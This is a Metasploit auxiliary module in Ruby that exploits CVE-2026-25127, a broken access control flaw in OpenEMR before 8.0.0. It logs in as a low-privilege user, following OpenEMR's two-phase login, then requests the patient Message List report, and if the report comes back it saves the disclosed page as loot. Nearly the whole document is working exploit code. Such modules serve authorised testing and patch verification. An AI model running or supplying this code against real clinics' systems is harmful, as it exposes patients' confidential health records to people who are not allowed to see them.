##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Broken Access Control',
        'Description' => %q{
          interface/reports/message_list.php in OpenEMR prior to 8.0.0 lacked a
          server-side ACL check, so a low-privilege user without the patients/med
          ACL could view the patient Message List report by issuing a direct
          request. Patch ad902d6 (8.0.0) adds AclMain::aclCheckCore('patients','med').

          This module authenticates as a low-privilege Front Office user and
          requests the Message List report. If the report is returned instead of
          an authorization denial, the target is vulnerable (CWE-284 broken access
          control).
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author / patch analysis
          'AMENDER'         # module author
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25127']
        ],
        'DisclosureDate' => 'Feb 20, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Low-privilege OpenEMR username', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'Password for the OpenEMR user', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  # Merge a Set-Cookie-derived cookie string into an accumulating jar hash.
  def merge_cookies(jar, cookie_str)
    return jar if cookie_str.nil? || cookie_str.empty?

    cookie_str.split(';').each do |pair|
      name, _, value = pair.strip.partition('=')
      next if name.empty?

      jar[name] = value
    end
    jar
  end

  def jar_to_header(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  # Log in as the low-priv user, following OpenEMR's two-phase login. Returns the
  # cookie header string for the authenticated session, or nil on failure.
  def do_login
    jar = {}

    # Step 1: GET the login screen to seed a PHP session id (best-effort; some
    # deployments do not set the cookie until the credential POST).
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    merge_cookies(jar, res.get_cookies) if res

    # Step 2: POST credentials to main_screen.php, threading any session cookie.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => jar_to_header(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from target during login.')
      return nil
    end

    merge_cookies(jar, res.get_cookies)

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # A successful OpenEMR login 302s to main.php?token_main=...; failure
    # redirects/renders the login screen again.
    if location.include?('login_screen.php') || body.include?('login_screen.php') ||
       location.include?('error=1') || body.include?('error=1')
      print_error('Login failed (redirected back to the login screen) - check USERNAME/PASSWORD/SITE.')
      return nil
    end

    # Two-phase login (OpenEMR 7.0.3+): the session is not fully authenticated
    # until the token_main redirect target is fetched.
    if location.include?('token_main')
      final_uri = location
      if final_uri =~ %r{^https?://}i
        final_uri = (URI.parse(final_uri).request_uri rescue final_uri)
      end

      res = send_request_cgi(
        'method' => 'GET',
        'uri' => final_uri,
        'cookie' => jar_to_header(jar)
      )
      merge_cookies(jar, res.get_cookies) if res
    elsif ![200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP status during login: #{res.code}")
      return nil
    end

    if jar.empty?
      print_error('Did not obtain a session cookie after login.')
      return nil
    end

    jar_to_header(jar)
  end

  def run
    print_status("Authenticating to OpenEMR at #{full_uri(normalize_uri(target_uri.path))} as '#{datastore['USERNAME']}'...")

    cookies = do_login
    return if cookies.nil?

    print_good('Authenticated low-privilege session established.')

    print_status('Requesting the Message List report (interface/reports/message_list.php)...')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response from target when requesting the Message List report.')
      return
    end

    body = res.body.to_s

    # Treat session/authorization failure strings as a definitive FAILURE,
    # regardless of HTTP status code.
    fail_markers = [
      'Not authorized',
      'Access denied',
      'login_screen.php',
      'unauthorized',
      'Site ID is missing',
      'session timeout',
      'Session timed out'
    ]

    fail_markers.each do |marker|
      if body.downcase.include?(marker.downcase)
        print_error("Access was denied or the session was invalid (matched: '#{marker}'). Target appears patched or unauthenticated.")
        return
      end
    end

    # Success requires the confirm pattern to actually appear in the report body.
    unless body.downcase.include?('message list')
      print_error("Response did not contain the expected 'Message List' report content; target is likely NOT vulnerable.")
      return
    end

    print_good('Vulnerable: low-privilege user retrieved the Message List report (CVE-2026-25127).')
    print_good("Evidence: response contained 'Message List' report content (#{body.length} bytes) with no authorization denial.")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: self.name,
      info: 'Low-privilege user accessed interface/reports/message_list.php without the patients/med ACL',
      refs: references
    )

    path = store_loot(
      'openemr.message_list',
      'text/html',
      rhost,
      body,
      'message_list.html',
      'OpenEMR Message List report disclosed to a low-privilege user'
    )
    print_good("Disclosed report saved to: #{path}")
  end
end
